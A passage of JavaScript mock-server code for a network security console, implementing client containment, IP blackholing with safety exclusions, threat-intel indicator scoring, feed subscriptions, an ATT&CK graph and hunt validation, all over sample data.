    client('52:54:00:12:34:56', '10.0.10.21', 'web1', null, 'QEMU', 'LAN', sw(2), true),
    client('a4:bb:6d:12:34:56', '10.0.10.20', 'desk1', null, 'Intel', 'LAN', sw(1), true),
    client('00:50:56:bd:00:61', '10.0.10.61', 'soc', 'airgap-secops', 'VMware', 'LAN', sw(1), true),
    client('d8:3a:dd:10:20:30', '10.0.20.77', 'living-room-tv', 'Living room TV', 'Samsung', 'IoT', sw(7), false, { blocked: true }),
    client('3c:28:6d:aa:bb:cc', '10.0.20.80', 'pixel-guest', 'Guest phone', 'Google', 'IoT', ap, true),
  ];
  const protectedList = [
    { mac: null, net: '10.0.10.61/32', reason: 'this airgap-secops server' },
    { mac: null, net: '10.0.10.1/32', reason: 'the UniFi console' },
    { mac: 'a4:bb:6d:12:34:56', net: null, reason: "the administrator's own device (unifi.admin_macs)" },
  ];
  const rec = (n, c, extra) => ({
    id: cid(n), mac: c.mac, ip: c.ip, label: c.name || c.hostname, action: 'block', state: 'active', minutes: 60, reason: '', alert_id: null, incident_id: null,
    source: 'ui', run_id: null, requested_by: 'analyst', approved_by: 'analyst', created: t(now - 20 * MIN), started: t(now - 20 * MIN), expires: t(now + 40 * MIN),
    ended: null, ended_by: null, end_reason: null, last_error: null, quarantine_ip: null, seconds_left: null, ...extra,
  });
  const records = [
    rec(1, clients[5], { minutes: 240, reason: 'Beaconing to 198.51.100.23, listed as bad by threat intel', incident_id: uuid(101), source: 'playbook', requested_by: 'playbook:new-device-beaconing', approved_by: 'admin', run_id: uuid(901), expires: t(now + 3 * HOUR + 40 * MIN) }),
    rec(2, clients[6], { state: 'pending', approved_by: null, started: null, expires: null, reason: 'Beaconing to 203.0.113.7', alert_id: uuid(1), incident_id: uuid(101), source: 'playbook', requested_by: 'playbook:new-device-beaconing', created: t(now - 4 * MIN) }),
    rec(3, clients[2], { state: 'released', created: t(now - 2 * 86400000), started: t(now - 2 * 86400000), expires: t(now - 2 * 86400000 + HOUR), ended: t(now - 2 * 86400000 + 25 * MIN), ended_by: 'analyst', end_reason: 'false positive', incident_id: uuid(102) }),
    rec(4, clients[0], { state: 'expired', minutes: 15, created: t(now - 3 * 86400000), started: t(now - 3 * 86400000), expires: t(now - 3 * 86400000 + 15 * MIN), ended: t(now - 3 * 86400000 + 15 * MIN), ended_by: 'system', end_reason: 'expired', alert_id: uuid(7001) }),
    rec(5, { mac: '', ip: null, name: '198.51.100.23' }, { action: 'blackhole', state: 'expired', minutes: 240, target: '198.51.100.23', domain: null, addresses: ['198.51.100.23'], wide: false, peers: 1, created: t(now - 86400000), started: t(now - 86400000), expires: t(now - 86400000 + 4 * HOUR), ended: t(now - 86400000 + 4 * HOUR), ended_by: 'system', end_reason: 'expired', incident_id: uuid(103), reason: 'Home Assistant login failures' }),
  ];
  return { clients, protected: protectedList, records, nextId: 100 };
}

// The server's blackhole rules in brief: never private, CGNAT, loopback, link-local, multicast or
// unique local ranges, Cloudflare's ranges or the gateway's WAN side; /24 (IPv4) and /48 (IPv6)
// are the widest without the wide flag; a domain resolves to its addresses when asked.
const HOLE_NEVER = [
  [/^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/, 'a private (RFC 1918) range; contain internal clients with block_client'],
  [/^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./, 'the carrier-grade NAT range (RFC 6598)'],
  [/^127\./, 'loopback'], [/^169\.254\./, 'link-local'], [/^(22[4-9]|23\d)\./, 'multicast'],
  [/^f[cd]/i, 'a unique local (private) IPv6 range'], [/^fe[89ab]/i, 'link-local'], [/^ff/i, 'multicast'],
  [/^(104\.(1[6-9]|2[0-7])\.|172\.(6[4-9]|7[01])\.|1\.[01]\.[01]\.|2606:4700:)/i, 'a Cloudflare range, which the estate\'s tunnels and DNS run through (unifi.allow_cloudflare)'],
  [/^198\.51\.100\.[12]$/, "the gateway's WAN address or its next hop"],
];
const HOLE_DOMAINS = { 'bad.example': ['203.0.113.7', '2001:db8:5::7'] };
const HOLE_PEERS = { '203.0.113.7': ['10.0.10.21', '10.0.10.40', '10.0.10.20', '10.0.20.80', '10.0.10.30', '10.0.20.77', '10.0.10.50', '10.0.10.51', '10.0.10.52', '10.0.10.53', '10.0.10.54', '10.0.10.55'] };

function holeCheck(c, target, wide) {
  const raw = String(target || '').trim().toLowerCase().replace(/\.$/, '');
  if (!raw) return { error: 'name the address, network or domain to blackhole' };
  const isIp = /^[0-9.]+(\/\d+)?$/.test(raw) || (raw.includes(':') && /^[0-9a-f:]+(\/\d+)?$/.test(raw));
  let addresses, domain = null, isWide = false;
  if (isIp) {
    const [addr, bits] = raw.split('/');
    const v6 = addr.includes(':');
    const max = v6 ? 128 : 32;
    const n = bits === undefined ? max : Number(bits);
    isWide = n < (v6 ? 48 : 24);
    addresses = [n === max ? addr : `${addr}/${n}`];
  } else if (/^([a-z0-9_-]+\.)+[a-z0-9-]{2,}$/.test(raw)) {
    domain = raw;
    addresses = HOLE_DOMAINS[raw];
    if (!addresses) return { error: `${raw} does not resolve to any address, so there is nothing to blackhole` };
  } else return { error: `"${raw}" is not an IP address, a network in CIDR form or a domain` };
  let reason = null;
  for (const a of addresses) {
    const hit = HOLE_NEVER.find(([re]) => re.test(a));
    if (hit) { reason = `${domain ? domain + ' resolves to ' + a + '; ' : ''}${a} cannot be blackholed: it is ${hit[1]}`; break; }
  }
  const sample = addresses.flatMap((a) => HOLE_PEERS[a] || []);
  const peers = { hosts: sample.length, connections: sample.length * 3, sample: sample.slice(0, 10) };
  const open = c.records.find((r) => r.action === 'blackhole' && ['active', 'pending'].includes(r.state) && (r.target === (domain || addresses[0]) || (r.addresses || []).some((x) => addresses.includes(x))));
  return { target: domain || addresses[0], domain, addresses, wide: isWide, wide_required: isWide && !wide, allowed: !reason && !open && !(isWide && !wide), reason, peers, peers_error: null, open: open || null };
}

function containRoutes({ st, p, method, Q, body, send, analyst, audit, me }) {
  const c = (st.contain ||= containSample(st.now));
  const now = Date.now();
  const left = (r) => ({ ...r, seconds_left: r.state === 'active' && r.expires ? Math.max(0, Math.round((new Date(r.expires) - now) / 1000)) : null });
  const PAST = ['released', 'expired', 'rejected', 'failed', 'lapsed'];
  const open = (mac) => c.records.find((r) => r.mac === mac && ['active', 'pending'].includes(r.state));
  const why = (cl) => {
    const hit = c.protected.find((x) => (x.mac && x.mac === cl.mac) || (x.net && cl.ip && x.net === cl.ip + '/32'));
    return hit ? `${cl.mac} is protected: it is ${hit.reason}` : null;
  };
  const view = (cl) => {
    const o = open(cl.mac);
    const r = why(cl);
    const asset = ((st.net && st.net.assets) || []).find((a) => a.mac === cl.mac);
    return { ...cl, label: cl.name || cl.hostname || cl.ip || cl.mac, protected: !!r, reason: r, asset_id: asset ? asset.id : null, vendor: (asset && asset.vendor) || cl.oui, containment: o ? { id: o.id, state: o.state, action: o.action } : null };
  };
  const find = (mac, ip) => c.clients.find((x) => (mac && x.mac === mac.toLowerCase()) || (!mac && ip && x.ip === ip));
  const alertOf = (id) => st.alerts.find((a) => a.id === id) || ((st.net ||= networkSample(st.now)).alerts || []).find((a) => a.id === id);
  let m;
  if (p === '/api/contain/status') {
    return send(200, {
      enabled: true, site: 'default', quarantine: true, quarantine_mode: 'fixed_ip', default_minutes: 60, max_minutes: 10080, durations: [15, 60, 240, 480, 1440, 4320, 10080], protected: c.protected,
      blackhole: { enabled: true, unsupported: null, cloudflare_allowed: false, never: ['198.51.100.9'], resolvers: ['10.0.10.1'], ntp_servers: [], wide_v4: 24, wide_v6: 48 },
    });
  }
  if (p === '/api/contain/blackhole/check') {
    const r = holeCheck(c, Q.target, Q.wide === 'true');
    return r.error ? send(400, { error: r.error }) : send(200, r.open ? { ...r, open: left(r.open) } : r);
  }
  if (p === '/api/contain' && method === 'GET') {
    const s = Q.state || 'all';
    const l = c.records.filter((r) => (s === 'all' || (s === 'past' ? PAST.includes(r.state) : r.state === s)) && (!Q.mac || r.mac === Q.mac.toLowerCase()) && (!Q.incident || r.incident_id === Q.incident));
    return send(200, l.slice().sort((a, b) => (a.created < b.created ? 1 : -1)).slice(0, Number(Q.limit) || 200).map(left));
  }
  if (p === '/api/contain' && method === 'POST' && body.action === 'blackhole') {
    if (analyst()) return undefined;
    if (!body.alert_id && !body.incident_id) return send(400, { error: 'a containment names the alert or incident it answers' });
    const alert = body.alert_id ? alertOf(body.alert_id) : null;
    if (body.alert_id && !alert) return send(404, { error: `alert ${body.alert_id} not found` });
    const r = holeCheck(c, body.target || body.ip, !!body.wide);
    if (r.error) return send(400, { error: r.error });
    if (r.reason) { audit('contain.refused', r.target, r.reason); return send(409, { error: r.reason }); }
    if (r.wide_required) return send(409, { error: `${r.target} is wider than /24 (IPv4) or /48 (IPv6): blackholing it needs the wide flag` });
    if (r.open) return send(409, { error: `${r.target} overlaps ${r.open.target}, which already has a ${r.open.state} blackhole (id ${r.open.id})` });
    const minutes = Number(body.minutes) || 60;
    if (body.dry_run) return send(200, { dry_run: true, would: { action: 'blackhole', target: r.target, domain: r.domain, addresses: r.addresses, wide: r.wide, minutes, peers: r.peers, approval: `approved by ${me.username}` } });
    const rec = {
      id: `0190c000-0000-7000-8000-${String(c.nextId++).padStart(12, '0')}`, mac: '', ip: null, label: r.target, action: 'blackhole', state: 'active', minutes, reason: body.reason || '',
      alert_id: body.alert_id || null, incident_id: body.incident_id || (alert && alert.incident_id) || null, source: 'ui', run_id: null, requested_by: me.username, approved_by: me.username,
      created: iso(now), started: iso(now), expires: iso(now + minutes * 60000), ended: null, ended_by: null, end_reason: null, last_error: null, quarantine_ip: null,
      target: r.target, domain: r.domain, addresses: r.addresses, wide: r.wide, peers: r.peers.hosts,
    };
    c.records.push(rec);
    audit('contain.blackhole', r.target, `${minutes} minutes`);
    const who = r.domain ? `${r.domain} (${r.addresses.join(', ')})` : r.target;
    if (rec.incident_id && st.timelines[rec.incident_id]) st.timelines[rec.incident_id].push({ id: `t${st.nextId++}`, time: iso(now), author: me.username, kind: 'action', text: `Blackholed ${who} at the UniFi gateway for ${minutes} minutes, approved by ${me.username}: traffic to and from it is dropped.`, data: null });
    return send(201, left(rec));
  }
  if (p === '/api/contain' && method === 'POST') {
    if (analyst()) return undefined;
    if (!body.alert_id && !body.incident_id) return send(400, { error: 'A containment must name the alert or incident it answers.' });
    const cl = find(body.mac, body.ip);
    if (!cl) return send(404, { error: `no UniFi client with ${body.mac ? 'MAC ' + body.mac : 'address ' + body.ip}` });
    const r = why(cl);
    if (r) { audit('contain.refused', cl.mac, r); return send(409, { error: r }); }
    if (open(cl.mac)) return send(409, { error: `${cl.mac} already has an ${open(cl.mac).state} containment` });
    const minutes = Number(body.minutes) || 60;
    if (minutes < 1 || minutes > 10080) return send(400, { error: 'minutes must be from 1 to 10080' });
    const alert = body.alert_id ? alertOf(body.alert_id) : null;
    if (body.alert_id && !alert) return send(404, { error: `alert ${body.alert_id} was not found` });
    const action = body.action === 'quarantine' ? 'quarantine' : 'block';
    if (body.dry_run) return send(200, { dry_run: true, would: { action, mac: cl.mac, ip: cl.ip, label: cl.name || cl.hostname, minutes, approval: `approved by ${me.username}` } });
    const rec = {
      id: `0190c000-0000-7000-8000-${String(c.nextId++).padStart(12, '0')}`, mac: cl.mac, ip: cl.ip, label: cl.name || cl.hostname || cl.mac, action, state: 'active', minutes, reason: body.reason || '',
      alert_id: body.alert_id || null, incident_id: body.incident_id || (alert && alert.incident_id) || null, source: 'ui', run_id: null, requested_by: me.username, approved_by: me.username,
      created: iso(now), started: iso(now), expires: iso(now + minutes * 60000), ended: null, ended_by: null, end_reason: null, last_error: null, quarantine_ip: action === 'quarantine' ? '10.99.0.10' : null,
    };
    c.records.push(rec);
    cl.blocked = action === 'block';
    audit(`contain.${action}`, cl.mac, `${minutes} minutes`);
    if (rec.incident_id && st.timelines[rec.incident_id]) st.timelines[rec.incident_id].push({ id: `t${st.nextId++}`, time: iso(now), author: me.username, kind: 'action', text: `Blocked ${rec.label} (${rec.mac}) at UniFi for ${minutes} minutes; it is lifted automatically.`, data: null });
    return send(201, left(rec));
  }
  if (p === '/api/contain/check') {
    const cl = find(Q.mac, Q.ip);
    if (!cl) return send(200, { mac: Q.mac || null, ip: Q.ip || null, client: null, protected: false, reason: null, open: null });
    const r = why(cl);
    const o = open(cl.mac);
    return send(200, { mac: cl.mac, ip: cl.ip, client: cl, protected: !!r, reason: r, open: o ? left(o) : null });
  }
  if (p === '/api/contain/clients') {
    const q = (Q.q || '').toLowerCase();
    return send(200, c.clients.filter((x) => !q || [x.mac, x.ip, x.hostname, x.name, x.oui, x.network].join(' ').toLowerCase().includes(q)).map(view));
  }
  if (p === '/api/contain/candidates') {
    let ents;
    if (Q.alert) { const a = alertOf(Q.alert); if (!a) return send(404, { error: 'No such alert.' }); ents = a.entities; }
    else if (Q.incident) { const inc = st.incidents.find((i) => i.id === Q.incident); if (!inc) return send(404, { error: 'No such incident.' }); ents = inc.alert_ids.flatMap((id) => (st.alerts.find((x) => x.id === id) || { entities: [] }).entities); }
    else return send(400, { error: 'give alert or incident' });
    const seen = new Set();
    const out = [];
    for (const e of ents) {
      if (!['ip', 'host'].includes(e.kind) || seen.has(e.kind + e.value)) continue;
      seen.add(e.kind + e.value);
      const cl = e.kind === 'ip' ? c.clients.find((x) => x.ip === e.value) : c.clients.find((x) => [x.hostname, x.name].some((n) => n && n.toLowerCase() === e.value.toLowerCase()));
      out.push({ entity: e, client: cl ? view(cl) : null });
    }
    return send(200, { enabled: true, candidates: out });
  }
  if ((m = /^\/api\/contain\/asset\/(.+)$/.exec(p))) {
    const id = decodeURIComponent(m[1]);
    const a = ((st.net ||= networkSample(st.now)).assets || []).find((x) => x.id === id);
    const mac = a ? a.mac : /^[0-9a-f]{2}(:[0-9a-f]{2}){5}$/i.test(id) ? id.toLowerCase() : null;
    if (!a && !mac) return send(404, { error: `asset ${id} was not found` });
    const cl = (mac && c.clients.find((x) => x.mac === mac)) || (a && c.clients.find((x) => a.ips.includes(x.ip)));
    const hist = cl ? c.records.filter((r) => r.mac === cl.mac).map(left) : [];
    const r = cl ? why(cl) : null;
    const o = cl && open(cl.mac);
    return send(200, { enabled: true, asset_id: a ? a.id : mac, mac: mac || null, client: cl || null, label: cl ? cl.name || cl.hostname : null, matched_by: cl ? (mac && cl.mac === mac ? 'mac' : 'ip') : null, protected: !!r, reason: r, open: o ? left(o) : null, containments: hist });
  }
  if ((m = /^\/api\/contain\/([^/]+)(?:\/(release|approve))?$/.exec(p))) {
    const r = c.records.find((x) => x.id === m[1]);
    if (!r) return send(404, { error: `containment ${m[1]} was not found` });
    if (!m[2] && method === 'GET') return send(200, left(r));
    if (method !== 'POST') return send(405, { error: 'Use POST.' });
    if (analyst()) return undefined;
    const cl = c.clients.find((x) => x.mac === r.mac);
    if (m[2] === 'release') {
      if (r.state !== 'active') return send(409, { error: `containment ${r.id} is ${r.state}, not active` });
      Object.assign(r, { state: 'released', ended: iso(now), ended_by: me.username, end_reason: body.reason || null });
      if (cl) cl.blocked = false;
      audit('contain.release', r.mac || r.target, body.reason || '');
      return send(200, left(r));
    }
    if (r.state !== 'pending') return send(409, { error: `containment ${r.id} is ${r.state}, not waiting for approval` });
    if (body.approve) {
      Object.assign(r, { state: 'active', approved_by: me.username, started: iso(now), expires: iso(now + r.minutes * 60000) });
      if (cl) cl.blocked = true;
      audit(r.action === 'blackhole' ? 'contain.blackhole' : 'contain.block', r.mac || r.target, `${r.minutes} minutes`);
    } else {
      Object.assign(r, { state: 'rejected', ended: iso(now), ended_by: me.username, end_reason: body.comment || null });
      audit('contain.reject', r.mac, body.comment || '');
    }
    return send(200, left(r));
  }
  return send(404, { error: `No route for ${method} ${p}.` });
}

function intelRoutes({ st, p, method, Q, body, send, admin, analyst, audit, me }) {
  const I = st.intel;
  const now = Date.now();
  const byId = new Map(I.objects.map((o) => [o.id, o]));
  const iocOf = (id) => st.iocs.find((i) => i.id === id);
  const node = (id) => {
    const o = byId.get(id);
    if (o) return { id: o.id, type: o.type, label: o.name, external_id: o.external_id };
    const [type, ...v] = id.split(':');
    return { id, type: 'indicator', label: v.join(':') || id, external_id: type };
  };
  const touching = (id) => I.edges.filter((e) => e.from === id || e.to === id);
  const rulesFor = (tid) => st.rules.filter((r) => r.enabled && r.techniques.some((t) => t === tid || t.startsWith(tid + '.'))).length;
  const tacticsFor = (tid) => st.attack.tactics.filter((t) => t.techniques.some((x) => x.id === tid)).map((t) => t.id);
  const kindOf = (id) => (byId.get(id) ? byId.get(id).type : 'indicator');

  // Score = the sum of the evidence held between 0 and 99; sightings marked by analysts add their own rules.
  const toIndicator = (ioc) => {
    const ex = I.extra[ioc.id] || {};
    const sg = I.sightings.filter((s) => s.ioc_id === ioc.id);
    const tp = sg.filter((s) => s.verdict === 'true_positive').length;
    const fp = sg.filter((s) => s.verdict === 'false_positive').length;
    const evidence = [...(ex.evidence || [{ rule: 'source-reliability', points: 30, detail: `${ioc.source} is rated C` }])];
    if (tp) evidence.push({ rule: 'sighting-true-positive', points: Math.min(30, tp * 10), detail: `${tp} sighting${tp === 1 ? '' : 's'} confirmed` });
    if (fp) evidence.push({ rule: 'sighting-false-positive', points: -25 * fp, detail: `${fp} sighting${fp === 1 ? '' : 's'} marked false` });
    const score = Math.max(0, Math.min(99, evidence.reduce((a, e) => a + e.points, 0)));
    const wlist = ex.warninglist || null;
    const status = wlist ? 'warninglisted' : ioc.expires && new Date(ioc.expires) < now ? 'expired' : score < 20 ? 'below_floor' : 'active';
    return {
      ...ioc, score, evidence, scored: iso(now), status, warninglist: wlist,
      sources: ex.sources || [{ source: ioc.source, reliability: 'C', confidence: ioc.confidence, first_seen: ioc.first_seen, last_seen: ioc.last_seen, count: 1 }],
      sightings: { total: sg.length, true_positive: tp, false_positive: fp },
    };
  };
  const linkedFor = (ioc) => {
    const me0 = `${ioc.type}:${ioc.value}`;
    const out = { actors: [], malware: [], reports: [] };
    for (const e of touching(me0)) {
      const n = node(e.from === me0 ? e.to : e.from);
      if (n.type === 'intrusion-set') out.actors.push(n); else if (n.type === 'malware') out.malware.push(n); else if (n.type === 'report') out.reports.push(n);
    }
    return out;
  };
  const sightingsOf = (Qs) => I.sightings.filter((s) => (!Qs.ioc || s.ioc_id === Qs.ioc) && (!Qs.hunt || s.hunt_id === Qs.hunt)
    && (!Qs.verdict || (Qs.verdict === 'unmarked' ? !s.verdict || s.verdict === 'unmarked' : s.verdict === Qs.verdict))).sort((a, b) => b.time.localeCompare(a.time));
  let m;

  // indicators, sightings, enrichment
  if (p === '/api/intel/indicators' && method === 'GET') {
    const q = (Q.q || '').toLowerCase();
    let l = st.iocs.map(toIndicator).filter((i) => (!Q.type || i.type === Q.type) && (!Q.source || i.sources.some((s) => s.source === Q.source))
      && (!Q.status || Q.status === 'all' || (Q.status === 'active' ? i.status === 'active' : i.status !== 'active')) && (!Q.min_score || i.score >= Number(Q.min_score))
      && (!q || [i.value, i.source, ...i.tags].join(' ').toLowerCase().includes(q)));
    l = Q.sort === 'score' ? l.sort((a, b) => b.score - a.score) : l.sort((a, b) => b.last_seen.localeCompare(a.last_seen));
    return send(200, l.slice(0, Math.min(Number(Q.limit) || 100, 1000)));
  }
  if ((m = /^\/api\/intel\/indicators\/([^/]+)$/.exec(p)) && method === 'GET') {
    const ioc = iocOf(decodeURIComponent(m[1]));
    return ioc ? send(200, { ...toIndicator(ioc), recent_sightings: sightingsOf({ ioc: ioc.id }).slice(0, 20), linked: linkedFor(ioc) }) : send(404, { error: 'No such indicator.' });
  }
  if (p === '/api/intel/rescore' && method === 'POST') { if (analyst()) return true; return send(200, { rescored: st.iocs.length }); }
  if (p === '/api/intel/sightings' && method === 'GET') return send(200, sightingsOf(Q).slice(0, Math.min(Number(Q.limit) || 100, 1000)));
  if ((m = /^\/api\/intel\/sightings\/([^/]+)$/.exec(p)) && method === 'PATCH') {
    if (analyst()) return true;
    const s = I.sightings.find((x) => x.id === decodeURIComponent(m[1]));
    if (!s) return send(404, { error: 'No such sighting.' });
    if (!['true_positive', 'false_positive', 'unmarked'].includes(body.verdict)) return send(400, { error: 'The verdict must be true_positive, false_positive or unmarked.' });
    const unmark = body.verdict === 'unmarked';
    Object.assign(s, { verdict: unmark ? '' : body.verdict, note: body.note ?? s.note, marked_by: unmark ? '' : me.username, marked_at: iso(now) });
    audit('intel.sighting', s.id, body.verdict);
    return send(200, s);
  }
  if (p === '/api/intel/enrich' && method === 'GET') {
    const v = Q.value || '';
    if (!v) return send(400, { error: 'The value is empty.' });
    const ioc = st.iocs.find((i) => i.value === v);
    const covering = st.iocs.filter((i) => i.type === 'cidr' && v.startsWith(i.value.split('.').slice(0, 3).join('.') + '.')).map(toIndicator);
    const ind = ioc ? toIndicator(ioc) : null;
    const linked = ioc ? linkedFor(ioc) : { actors: [], malware: [], reports: [] };
    const sg = ioc ? sightingsOf({ ioc: ioc.id }) : [];
    return send(200, {
      value: v, type: ioc ? ioc.type : 'ip', indicator: ind, covering, warninglist: ind ? ind.warninglist : null,
      sightings: { total: sg.length, true_positive: sg.filter((s) => s.verdict === 'true_positive').length, false_positive: sg.filter((s) => s.verdict === 'false_positive').length, recent: sg.slice(0, 5) },
      ...linked,
    });
  }

  // subscriptions
  if (p === '/api/intel/parsers') return send(200, I.parsers);
  if (p === '/api/intel/subscriptions' && method === 'GET') return send(200, I.feeds);
  if (p === '/api/intel/subscriptions' && method === 'POST') {
    if (admin()) return true;
    if (!body.name || !body.url || !body.parser) return send(400, { error: 'A subscription needs a name, url and parser.' });
    if (I.feeds.some((f) => f.name === body.name)) return send(400, { error: 'That subscription already exists.' });
    const f = { title: body.name, format: 'text', schedule_secs: 86400, min_interval_secs: 300, enabled: false, reliability: 'C', licence: '', api_key_file: '', key_set: false, auth: 'none', tags: [], severity: 'medium', max_bytes: 5000000, builtin: false, last_run: null, last_status: '', last_error: '', last_ok: null, next_run: null, last_counts: { added: 0, updated: 0, skipped: 0, objects: 0, vulns: 0 }, indicators: 0, ...body };
    I.feeds.push(f); audit('feed.create', f.name);
    return send(201, f);
  }
  if ((m = /^\/api\/intel\/subscriptions\/([^/]+?)(\/run)?$/.exec(p))) {
    const f = I.feeds.find((x) => x.name === decodeURIComponent(m[1]));
    if (!f) return send(404, { error: 'No such subscription.' });
    if (m[2] && method === 'POST') {
      if (analyst()) return true;
      if (!I.feedsEnabled) return send(409, { error: 'Feeds are switched off (intel.feeds_enabled is false).' });
      if (f.last_run && now - new Date(f.last_run).getTime() < f.min_interval_secs * 1000) return send(429, { error: `${f.name} ran less than ${f.min_interval_secs} seconds ago; try again later.` });
      Object.assign(f, { last_run: iso(now), last_status: 'ok', last_error: '', last_ok: iso(now), last_counts: { added: 2, updated: 1, skipped: 0, objects: 0, vulns: 0 } });
      return send(200, { feed: f.name, status: 'ok', added: 2, updated: 1, skipped: 0, objects: 0, vulns: 0, error: '' });
    }
    if (method === 'GET') return send(200, f);
    if (method === 'PATCH') {
      if (analyst()) return true;
      if (Object.keys(body).some((k) => k !== 'enabled') && admin()) return true;
      Object.assign(f, body); audit('feed.update', f.name, Object.keys(body).join(', '));
      return send(200, f);
    }
    if (method === 'DELETE') {
      if (admin()) return true;
      if (f.builtin) return send(400, { error: 'A shipped subscription cannot be deleted; disable it instead.' });
      I.feeds = I.feeds.filter((x) => x !== f);
      return send(204);
    }
  }

  // knowledge graph, actors, ATT&CK
  if (p === '/api/intel/graph/objects' && method === 'GET') {
    const q = (Q.q || '').toLowerCase();
    return send(200, I.objects.filter((o) => (!Q.type || o.type === Q.type) && (!q || [o.name, o.external_id, ...o.aliases].join(' ').toLowerCase().includes(q))).slice(0, Number(Q.limit) || 50));
  }
  if ((m = /^\/api\/intel\/graph\/objects\/(.+)$/.exec(p)) && method === 'GET') {
    const o = byId.get(decodeURIComponent(m[1]));
    return o ? send(200, { object: { ...o, data: {} }, relations: touching(o.id) }) : send(404, { error: 'No such object.' });
  }
  const sub = (ids, edgeList) => ({ nodes: [...ids].map(node), edges: edgeList.filter((e) => ids.has(e.from) && ids.has(e.to)) });
  if (p === '/api/intel/graph/neighbors' && method === 'GET') {
    if (!Q.id) return send(400, { error: 'The id is empty.' });
    const depth = Math.min(3, Math.max(1, Number(Q.depth) || 1));
    const seen = new Set([Q.id]);
    let frontier = [Q.id];
    for (let d = 0; d < depth; d++) {
      const next = [];
      for (const id of frontier) for (const e of touching(id)) for (const x of [e.from, e.to]) if (!seen.has(x)) { seen.add(x); next.push(x); }
      frontier = next;
    }
    return send(200, sub(seen, I.edges));
  }
  if (p === '/api/intel/graph/path' && method === 'GET') {
    const prev = new Map([[Q.from, null]]);
    const queue = [Q.from];
    while (queue.length && !prev.has(Q.to)) {
      const id = queue.shift();
      for (const e of touching(id)) for (const x of [e.from, e.to]) if (!prev.has(x)) { prev.set(x, id); queue.push(x); }
    }
    if (!prev.has(Q.to)) return send(200, { nodes: [], edges: [] });
    const ids = new Set();
    for (let c = Q.to; c; c = prev.get(c)) ids.add(c);
    return send(200, sub(ids, I.edges.filter((e) => prev.get(e.from) === e.to || prev.get(e.to) === e.from)));
  }
  if (p === '/api/intel/graph/indicator' && method === 'GET') {
    const id = st.iocs.map((i) => `${i.type}:${i.value}`).find((x) => x.endsWith(':' + Q.value));
    if (!id) return send(200, { nodes: [], edges: [] });
    return send(200, sub(new Set([id, ...touching(id).flatMap((e) => [e.from, e.to])]), I.edges));
  }
  const techniquesOf = (id) => I.edges.filter((e) => e.from === id && kindOf(e.to) === 'attack-pattern').map((e) => byId.get(e.to));
  const summary = (o) => {
    const t = techniquesOf(o.id);
    return { id: o.id, type: o.type, name: o.name, external_id: o.external_id, aliases: o.aliases, techniques: t.length, covered: t.filter((x) => rulesFor(x.external_id) > 0).length, indicators: I.edges.filter((e) => e.to === o.id && kindOf(e.from) === 'indicator').length };
  };
  const listOf = (types) => I.objects.filter((o) => types.includes(o.type) && (!Q.q || [o.name, o.external_id, ...o.aliases].join(' ').toLowerCase().includes(Q.q.toLowerCase())));
  if (p === '/api/intel/actors' && method === 'GET') return send(200, listOf(['intrusion-set', 'threat-actor']).map(summary));
  if (p === '/api/intel/malware' && method === 'GET') return send(200, listOf(['malware', 'tool']).map(summary));
  if ((m = /^\/api\/intel\/(actors|malware)\/(.+)$/.exec(p)) && method === 'GET') {
    const o = byId.get(decodeURIComponent(m[2]));
    if (!o) return send(404, { error: 'No such profile.' });
    const t = techniquesOf(o.id).map((x) => ({ id: x.external_id, name: x.name, tactics: tacticsFor(x.external_id), rules: rulesFor(x.external_id), covered: rulesFor(x.external_id) > 0 }));
    const covered = t.filter((x) => x.covered).length;
    return send(200, {
      id: o.id, type: o.type, name: o.name, external_id: o.external_id, description: o.description, aliases: o.aliases, techniques: t,
      software: I.edges.filter((e) => e.from === o.id && kindOf(e.to) === 'malware').map((e) => node(e.to)),
      used_by: I.edges.filter((e) => e.to === o.id && e.rel === 'uses').map((e) => node(e.from)),
      indicators: I.edges.filter((e) => e.to === o.id && kindOf(e.from) === 'indicator').map((e) => {
        const [type, ...v] = e.from.split(':');
        const value = v.join(':');
        const ioc = st.iocs.find((i) => i.value === value);
        return { type, value, ioc_id: ioc ? ioc.id : '' };
      }),
      reports: I.edges.filter((e) => e.to === o.id && kindOf(e.from) === 'report').map((e) => node(e.from)),
      coverage: { covered, total: t.length, percent: t.length ? Math.round((covered / t.length) * 1000) / 10 : 0 },
    });
  }
  if (p === '/api/intel/attack' && method === 'GET') {
    const users = (tid) => I.edges.filter((e) => e.rel === 'uses' && byId.get(e.to) && byId.get(e.to).external_id === tid).map((e) => byId.get(e.from).name);
    const tactics = st.attack.tactics.map((t) => ({ id: t.id, shortname: t.id, name: t.name, techniques: t.techniques.map((x) => ({ id: x.id, name: x.name, used_by: users(x.id).length, adversaries: users(x.id), rules: rulesFor(x.id), covered: rulesFor(x.id) > 0 })) }));
    const all = tactics.flatMap((t) => t.techniques);
    return send(200, { loaded: I.attackLoaded, tactics, stats: { techniques: all.length, used: all.filter((x) => x.used_by).length, covered: all.filter((x) => x.covered).length, used_covered: all.filter((x) => x.used_by && x.covered).length } });
  }

  // hunts
  const checkHunt = (b) => {
    if (b.kind === 'yara') {
      const names = [...String(b.source || '').matchAll(/^\s*rule\s+(\w+)/gm)].map((x) => x[1]);
      return names.length ? { ok: true, error: '', rules: names } : { ok: false, error: 'line 1: expected a rule declaration', rules: [] };
    }
    if (b.kind !== 'pattern') return { ok: false, error: 'The kind must be yara or pattern.', rules: [] };
    if (b.query) return b.query.includes('|') ? { ok: false, error: 'A pattern search has no pipes.', rules: [] } : { ok: true, error: '', rules: [] };
    const bad = (b.conditions || []).find((c) => !['eq', 'ne', 'contains', 'startswith', 'endswith', 'regex', 'cidr'].includes(c.op));
    if (bad) return { ok: false, error: `unknown operator ${bad.op}`, rules: [] };
    return (b.conditions || []).length ? { ok: true, error: '', rules: [] } : { ok: false, error: 'A pattern hunt needs a query or conditions.', rules: [] };
  };
  const condHit = (e, c) => {
    const v = String(e[c.field] ?? e.fields?.[c.field] ?? '');
    if (c.op === 'eq') return v === c.value;
    if (c.op === 'ne') return v !== c.value;
    if (c.op === 'contains') return v.includes(c.value);
    if (c.op === 'startswith') return v.startsWith(c.value);
    if (c.op === 'endswith') return v.endsWith(c.value);
    if (c.op === 'cidr') return v.startsWith(c.value.split('.').slice(0, 3).join('.') + '.');
    try { return new RegExp(c.value).test(v); } catch { return false; }
  };
  if (p === '/api/intel/hunts/validate' && method === 'POST') return send(200, checkHunt(body));
  if (p === '/api/intel/hunts/test' && method === 'POST') {
    const v = checkHunt(body);
    if (!v.ok) return send(400, { error: v.error });
    if (body.kind === 'yara') return send(200, { matches: String(body.sample || '').includes('eval(') ? v.rules : [] });
